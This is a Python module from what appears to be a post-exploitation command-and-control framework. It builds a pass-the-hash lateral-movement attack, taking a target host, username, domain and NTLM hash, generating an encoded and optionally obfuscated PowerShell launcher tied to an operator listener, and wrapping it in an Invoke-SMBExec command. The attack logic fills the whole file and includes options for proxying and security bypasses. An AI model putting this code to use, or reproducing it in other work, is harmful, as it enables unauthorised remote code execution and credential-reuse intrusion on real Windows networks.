from simaptic.server.core.exceptions import ModuleValidationException
from simaptic.server.core.module_context import ModuleContext
from simaptic.server.core.module_models import ModuleResult


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:
        params = context.params
        # staging options
        listener_name = params["Listener"]
        command = params["Command"]
        computer_name = params["ComputerName"]
        user_name = params["Username"]
        ntlm_hash = params["Hash"]
        domain = params["Domain"]
        params["Service"]
        user_agent = params["UserAgent"]
        proxy = params["Proxy"]
        proxy_creds = params["ProxyCreds"]
        launcher_obfuscate = params["Obfuscate"]
        launcher_obfuscate_command = params["ObfuscateCommand"]

        # Only "Command" or "Listener" but not both
        if listener_name == "" and command == "":
            raise ModuleValidationException("Listener or Command required")
        if listener_name and command:
            raise ModuleValidationException(
                "[!] Cannot use Listener and Command at the same time"
            )

        if (
            not context.main_menu.listenersv2.get_active_listener_by_name(listener_name)
            and not command
        ):
            # not a valid listener, return nothing for the script
            raise ModuleValidationException("Invalid listener: " + listener_name)

        if listener_name:
            # generate the PowerShell one-liner with all of the proper options set
            launcher = context.main_menu.stagergenv2.generate_launcher(
                listener_name=listener_name,
                language="powershell",
                encode=True,
                user_agent=user_agent,
                obfuscate=launcher_obfuscate,
                obfuscation_command=launcher_obfuscate_command,
                proxy=proxy,
                proxy_creds=proxy_creds,
                bypasses=params["Bypasses"],
            )

            if launcher == "":
                raise ModuleValidationException("Error in launcher generation.")

            Cmd = (
                "%COMSPEC% /C start /b C:\\Windows\\System32\\WindowsPowershell\\v1.0\\"
                + launcher
            )

        else:
            Cmd = "%COMSPEC% /C start /b " + command

        script_end = f"Invoke-SMBExec -Target {computer_name} -Username {user_name} -Domain {domain} -Hash {ntlm_hash} -Command '{Cmd}'"
        outputf = params.get("OutputFunction", "Out-String")
        script_end += (
            f" | {outputf} | "
            + '%{$_ + "`n"};"`n'
            + str(context.module.name.split("/")[-1])
            + ' completed!"'
        )

        return context.finish(script_end)
